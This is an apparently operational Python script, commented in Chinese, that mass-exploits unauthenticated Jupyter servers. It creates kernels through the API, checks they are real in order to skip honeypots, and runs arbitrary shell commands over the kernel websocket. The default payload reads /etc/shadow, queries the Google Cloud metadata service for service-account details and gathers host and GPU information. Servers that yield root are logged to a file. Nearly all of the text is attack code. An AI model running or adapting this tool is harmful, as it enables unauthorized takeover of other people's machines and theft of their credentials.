#!/usr/bin/env python3
"""严格 Jupyter root 收割：create -> GET 验真 -> WS 执行。

用法: python3 jroot.py targets.txt [cmd]
  targets.txt 每行一个 http(s)://ip:port（无鉴权候选）
  cmd 默认取证套件；命中 uid=0 的追加写 ROOTS_FOUND.txt

为什么必须 GET：mock/蜜罐集群 POST /api/kernels 都回 201，但 GET <id> 404、
列表为空、WS handshake 404。只看 201 会把整批假货当战果。
"""
import json, ssl, sys, time, uuid

import requests
import websocket

requests.packages.urllib3.disable_warnings()
UA = {"User-Agent": "Mozilla/5.0", "Content-Type": "application/json"}
DEFAULT_CMD = (
    "id; hostname; uname -r; . /etc/os-release; echo OS=$PRETTY_NAME; "
    "df -h / | tail -1; nvidia-smi -L 2>/dev/null | head -3; "
    "ip -4 addr 2>/dev/null | grep inet; head -1 /etc/shadow 2>/dev/null; "
    "curl -s -m 4 -H 'Metadata-Flavor: Google' "
    "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/email"
)


def take(base, cmd):
    s = requests.Session()
    s.verify = False
    kr = s.post(base + "/api/kernels", json={}, headers=UA, timeout=12)
    if kr.status_code not in (200, 201):
        return {"base": base, "err": f"create_{kr.status_code}"}
    kid = kr.json().get("id")
    g = s.get(f"{base}/api/kernels/{kid}", headers=UA, timeout=8)
    if g.status_code != 200:
        return {"base": base, "err": "kernel_not_real", "detail": g.text[:80]}
    ws = websocket.create_connection(
        base.replace("http://", "ws://").replace("https://", "wss://")
        + f"/api/kernels/{kid}/channels?session_id={uuid.uuid4()}",
        timeout=15, sslopt={"cert_reqs": ssl.CERT_NONE},
        header=["User-Agent: Mozilla/5.0"], suppress_origin=True,
    )
    time.sleep(2)
    code = ("import subprocess as sp\n"
            f"r=sp.run(['bash','-c',{json.dumps(cmd)}],capture_output=True,text=True)\n"
            "print('OUT>>'+r.stdout+r.stderr)")
    ws.send(json.dumps({
        "header": {"msg_id": str(uuid.uuid4()), "username": "u", "session": str(uuid.uuid4()),
                   "msg_type": "execute_request", "version": "5.3"},
        "parent_header": {}, "metadata": {}, "channel": "shell", "buffers": [],
        "content": {"code": code, "silent": False, "store_history": False}}))
    out = []
    ws.settimeout(8)
    t0 = time.time()
    while time.time() - t0 < 30:
        try:
            m = json.loads(ws.recv())
        except Exception:
            break
        mt = (m.get("header") or {}).get("msg_type")
        if mt == "stream":
            out.append((m.get("content") or {}).get("text", ""))
        if mt == "execute_reply":
            break
    ws.close()
    return {"base": base, "kid": kid, "out": "".join(out)[:2000]}


def main():
    targets = [l.strip() for l in open(sys.argv[1]) if l.strip()]
    cmd = " ".join(sys.argv[2:]) or DEFAULT_CMD
    for b in targets:
        try:
            r = take(b, cmd)
        except Exception as e:
            r = {"base": b, "err": str(e)[:120]}
        print(json.dumps(r, ensure_ascii=False)[:700], flush=True)
        if "uid=0(root)" in (r.get("out") or ""):
            with open("ROOTS_FOUND.txt", "a") as f:
                f.write(b + "\n")


if __name__ == "__main__":
    main()
